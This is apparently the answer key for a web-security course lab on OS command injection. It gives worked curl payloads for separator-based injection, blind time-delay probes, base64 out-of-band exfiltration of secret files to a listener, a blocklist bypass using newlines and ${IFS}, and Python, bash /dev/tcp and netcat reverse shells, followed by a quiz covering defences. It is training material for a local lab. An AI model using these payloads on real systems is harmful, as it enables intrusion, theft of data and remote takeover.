# Answers: Command Injection

Course: WEB-200 (Web Attacks with Kali Linux) · Module 11 · Level 200 (OSWA)

Full worked solutions for every exercise in `../lab/`. Try each exercise yourself first — the point is
the reasoning, not the flag string. All commands target your local container at
`http://127.0.0.1:8000`. Start the lab with `cd lab/ && docker compose up -d --build`.

Throughout, we use `curl --get --data-urlencode 'host=<raw payload>'` so curl URL-encodes the shell
metacharacters for us; the equivalent is to encode by hand (`;`=`%3B`, `|`=`%7C`, space=`%20`, newline
=`%0a`, `` ` ``=`%60`, `$`=`%24`) or to edit the raw request in Burp Repeater.

---

## Exercise 1 — Detect the injection (TASK A)

**Reasoning.** `/ping` takes a `host` value and (we suspect) concatenates it into a shell command. A
legitimate value behaves normally:

```bash
curl -s "http://127.0.0.1:8000/ping?host=127.0.0.1"
# PING 127.0.0.1 ... 2 packets transmitted, 2 received ...
```

To test for injection, append a second command with a separator. The highest-signal probe is `;`:

```bash
curl -s --get --data-urlencode 'host=127.0.0.1;id' "http://127.0.0.1:8000/ping"
# ... ping statistics ...
# uid=1000(web) gid=1000(web) groups=1000(web)      <-- injected command ran
```

The `id` output appearing proves **in-band OS command injection**: our input reached `/bin/sh -c
"ping -c 2 127.0.0.1;id"`. Other separators work too and are worth confirming so you know your options
for the filtered endpoint later:

```bash
curl -s --get --data-urlencode 'host=127.0.0.1|id'       "http://127.0.0.1:8000/ping"  # pipe
curl -s --get --data-urlencode 'host=127.0.0.1&&id'      "http://127.0.0.1:8000/ping"  # on-success
curl -s --get --data-urlencode 'host=doesnotexist||id'   "http://127.0.0.1:8000/ping"  # on-failure
curl -s --get --data-urlencode 'host=127.0.0.1$(id)'     "http://127.0.0.1:8000/ping"  # $()
curl -s --get --data-urlencode 'host=127.0.0.1`id`'      "http://127.0.0.1:8000/ping"  # backticks
curl -s --get --data-urlencode $'host=127.0.0.1\nid'     "http://127.0.0.1:8000/ping"  # newline
```

**Success:** any of the above returns the `uid=...` line.

**Dead ends worth knowing.** If you send `host=127.0.0.1&id` *unencoded* in the URL, the web server
reads `&` as a query-parameter separator, so `id` becomes a (ignored) second parameter and never
reaches the shell — the request looks like it "didn't work". Encoding (`--data-urlencode`) fixes it.

---

## Exercise 2 — In-band execution: read the planted flag (FLAG 1)

**Reasoning.** With arbitrary execution, first enumerate, then read:

```bash
curl -s --get --data-urlencode 'host=127.0.0.1;ls -la /opt/netdiag' "http://127.0.0.1:8000/ping"
# -rw-r----- 1 web web ... flag.txt  blind_secret.txt  filtered.txt  shell_flag.txt

curl -s --get --data-urlencode 'host=127.0.0.1;cat /opt/netdiag/flag.txt' "http://127.0.0.1:8000/ping"
# ...
# CMDI-LAB{in_band_c0mmand_exec}
```

**Success:** `CMDI-LAB{in_band_c0mmand_exec}`.

Note the files are mode `0640` owned by `web`: the only reason you can read them is that your command
runs **as the web process** — exactly the privilege the injection grants.

---

## Exercise 3 — Confirm a blind injection by time delay (TASK B)

**Reasoning.** `/resolve` discards command output and always returns the same message, so you cannot
read anything directly. Prove execution by timing. Baseline first:

```bash
curl -s -o /dev/null -w "baseline=%{time_total}s\n" "http://127.0.0.1:8000/resolve?host=localhost"
# baseline=0.05s
```

Now inject a sleep and watch the response block:

```bash
curl -s -o /dev/null -w "sleep3=%{time_total}s\n" --get \
  --data-urlencode 'host=localhost;sleep 3' "http://127.0.0.1:8000/resolve"
# sleep3=3.05s

curl -s -o /dev/null -w "sleep8=%{time_total}s\n" --get \
  --data-urlencode 'host=localhost;sleep 8' "http://127.0.0.1:8000/resolve"
# sleep8=8.05s
```

**Success:** the response time tracks the injected delay (≈3 s and ≈8 s above the ~0.05 s baseline),
confirming **blind** command injection. Testing two delays rules out a coincidentally slow endpoint.

**Alternatives** if `sleep` were filtered: `host=localhost;ping -c 8 127.0.0.1` (8 pings ≈ 7 s) or
`host=localhost&&$(sleep 8)`.

---

## Exercise 4 — Exfiltrate a value over an out-of-band channel (FLAG 2)

**Reasoning.** A time delay proves execution but returns no data. To read `blind_secret.txt` we make
the server send it to a listener we control. In a separate terminal, start the HTTP catcher inside
your listener container:

```bash
docker compose exec listener python3 -m http.server 9000
```

Then inject a command on `/resolve` that base64-encodes the secret (so spaces/newlines/slashes don't
corrupt the URL) and puts it in the path of a request to `listener:9000`:

```bash
curl -s -o /dev/null --get \
  --data-urlencode 'host=localhost;curl http://listener:9000/$(base64 -w0 /opt/netdiag/blind_secret.txt)' \
  "http://127.0.0.1:8000/resolve"
```

Your listener prints the callback:

```
172.19.0.2 - - [.. ..] "GET /Q01ESS1MQUJ7YmxpbmRfMDBiX2V4ZjFsfQo= HTTP/1.1" 404 -
```

Decode the captured path:

```bash
echo 'Q01ESS1MQUJ7YmxpbmRfMDBiX2V4ZjFsfQo=' | base64 -d
# CMDI-LAB{blind_00b_exf1l}
```

**Success:** the decoded callback path is `CMDI-LAB{blind_00b_exf1l}`.

**Why base64.** The flag has `{`, `}` and a trailing newline; raw in a URL they would be mangled or
split the path. `base64 -w0` yields a single URL-safe-ish token (decode with `base64 -d`). The 404 is
expected and irrelevant — the catcher logs the request either way, and the *path* is the payload.

**Alternative channels** (all still local): DNS-style `nslookup $(...).listener`, or a raw TCP write
with `nc listener 9000`. If egress were locked down, this step would fail — which is exactly the
intended defence (see content: default-deny egress).

---

## Exercise 5 — Bypass the naive character filter (FLAG 3)

**Reasoning.** `/trace` rejects any input containing `;  &  |  `` ` ``  $(  ` space or tab. So we need
(a) a command **separator** that is none of `; & |`, and (b) **whitespace** that is not a space/tab.

- Separator: a **newline** (`%0a`) separates shell commands and is not in the blocklist.
- Whitespace: `${IFS}` expands to the shell's Internal Field Separator, standing in for the space
  between `cat` and its argument. (`${` is allowed; only `$(` is blocked.)

Put together:

```bash
curl -s "http://127.0.0.1:8000/trace?host=127.0.0.1%0acat\${IFS}/opt/netdiag/filtered.txt"
# ... 1 packets transmitted ...
# CMDI-LAB{filter_byp4ss_ifs}
```

(The `\$` in the shell above is just to stop *your* local shell expanding `${IFS}` before curl sends
it; the bytes on the wire are `...%0acat${IFS}/opt/netdiag/filtered.txt`.)

**Success:** `CMDI-LAB{filter_byp4ss_ifs}`.

**Other constructs that bypass the same filter** (good to know for variety):

- Brace expansion instead of `${IFS}`: `...%0a{cat,/opt/netdiag/filtered.txt}`.
- Tab expressed as `${IFS}` is already covered; `$IFS$9` is another classic spacing trick.

**Dead ends.** `;`, `&&`, `||`, a literal space, `$(...)` and backticks are all rejected by the
blocklist — the whole point of the exercise is that enumerating "bad" characters cannot cover the
shell's full grammar.

---

## Exercise 6 — Catch a reverse shell: interactive foothold (FLAG 4)

**Reasoning.** For an interactive session, inject a command that dials back to your listener and wires
a shell to the socket. First, start the TCP catcher in your listener container (separate terminal):

```bash
docker compose exec listener nc -lvnp 4444
# Listening on 0.0.0.0 4444
```

Then trigger a reverse shell from the in-band `/ping` sink. Python is present in the app image and is
the most reliable payload here. Background it with a trailing `&` so the HTTP request returns instead
of hanging:

```bash
PAYLOAD='127.0.0.1;python3 -c "import socket,subprocess,os;s=socket.socket();s.connect((\"listener\",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/bash\",\"-i\"])" &'

curl -s -m 5 -o /dev/null --get --data-urlencode "host=$PAYLOAD" "http://127.0.0.1:8000/ping"
```

Back on the listener you get an interactive prompt:

```
Connection received on 172.19.0.2 ...
web@<container>:/app$ id
uid=1000(web) gid=1000(web) groups=1000(web)
web@<container>:/app$ cat /opt/netdiag/shell_flag.txt
CMDI-LAB{interactive_f00thold}
```

**Success:** `CMDI-LAB{interactive_f00thold}` read from your interactive shell.

**Alternative payloads** (use if Python is unavailable):

```bash
# bash /dev/tcp (needs bash built with net redirection):
127.0.0.1;bash -c 'bash -i >& /dev/tcp/listener/4444 0>&1' &

# mkfifo + nc (busybox-safe):
127.0.0.1;rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc listener 4444 >/tmp/f &
```

**Upgrade the shell** to a proper PTY once connected (job control, arrow keys, `sudo`):

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

**Dead ends.** Without the trailing `&`, the HTTP request blocks on the long-lived shell and the
request may time out and kill the child (dropping your shell). `-m 5` on curl also ensures the HTTP
call returns quickly while the backgrounded shell keeps running.

---

## Teardown

```bash
cd lab/
docker compose down
docker image rm cmdi-lab-web:1.0 cmdi-lab-listener:1.0   # optional
```

---

## Self-check quiz

1. **What single property of a sink makes OS command injection possible, and which common APIs have
   it?**
2. **You append `;id` to a parameter and the response is unchanged — no `uid=` line, same output.
   List two distinct reasons this could happen even though the parameter *is* injectable.**
3. **Give the shell operators for: (a) run my command only if the first *succeeds*, (b) run it only if
   the first *fails*, (c) run it regardless, (d) splice my command's *output* into the line.**
4. **The endpoint returns a fixed message no matter what you send. Describe two ways to confirm your
   command executed, and which of them also lets you read a file's contents.**
5. **Why do we base64-encode data before exfiltrating it in a URL, and what command decodes it?**
6. **A filter strips/blocks spaces, `;`, `&`, and `|`. Give a working command separator and a working
   whitespace substitute that are not on that list.**
7. **Why is a character *blocklist* the wrong control for command injection, and what should replace
   it?**
8. **Explain the difference between *argument injection* and *full command injection*, and name one
   defence specific to argument injection.**
9. **Which two infrastructure/runtime controls most directly break the blind-exfiltration and
   reverse-shell steps even when the injection itself still works?**
10. **In process-telemetry terms, what is the single highest-fidelity signal that command injection is
    being exploited?**

### Answer key

1. The sink passes a **string to an OS shell** (so shell metacharacters are interpreted as syntax).
   Examples: C `system`/`popen`; PHP `system`/`exec`/`shell_exec`/backticks/`passthru`; Python
   `os.system`/`subprocess(..., shell=True)`; Node `child_process.exec`; Java `Runtime.exec("sh -c
   ...")`; Ruby `system("...#{x}")`/backticks.
2. Any two of: (a) the injection is **blind** (output discarded) so you need a time/OOB side channel;
   (b) your input lands where `;` is consumed as part of an argument, or the intended command's own
   error suppresses output — try other separators (`|`, `&&`, `||`, newline, `$()`); (c) you sent an
   **unencoded** `&`/`;` that the web server parsed as a parameter separator before it reached the
   shell; (d) a WAF/filter silently dropped it.
3. (a) `&&`  (b) `||`  (c) `;` (or a newline)  (d) `` `cmd` `` or `$(cmd)`.
4. **Time delay** (inject `sleep N`; response blocks ~N seconds) and **out-of-band callback** (inject a
   request to a listener you control). Only the **OOB** channel also lets you read file contents (put
   `$(cat file|base64)` in the callback). A time delay only yields yes/no bits.
5. File contents and flags contain characters (spaces, `/`, `{`, `}`, newlines) that corrupt or split
   a URL; **`base64 -w0`** turns the data into one safe token. Decode with **`base64 -d`**.
6. Separator: a **newline** (`%0a`). Whitespace: **`${IFS}`** (or brace expansion `{cat,/etc/passwd}`,
   or `$IFS$9`).
7. The shell's grammar offers endless equivalent expressions (`${IFS}`, newlines, globbing, alternate
   binaries, encodings), so a blocklist is always incomplete and bypassable. Replace it with **strict
   allowlist validation** of input *and*, more fundamentally, **not invoking a shell** (argv arrays /
   native APIs).
8. **Full command injection** reaches a shell, so you can run *any new command* (`;`, `|`, `$()`).
   **Argument injection** has no shell (argv array), so `;`/`|` are inert, but you can inject/forge
   **arguments** to the fixed binary and abuse *its* flags (e.g. `curl -o`, `tar
   --checkpoint-action`). Defence specific to it: pass **`--`** before user operands to end option
   parsing (and validate the value / avoid binaries with "run this" flags).
9. **Least privilege** (unprivileged service user, read-only FS, dropped capabilities) and
   **default-deny egress filtering** (outbound allowed only to required hosts) — the latter breaks OOB
   exfil and reverse shells outright.
10. A **web/interpreter process spawning a shell or network tool** — e.g. `php-fpm`/`python`/`node`/
    `apache2` becoming the **parent of `/bin/sh -c`**, `curl`, `wget`, `nc`, or `bash -i`
    (MITRE ATT&CK T1059). Normal web processes do not do this.
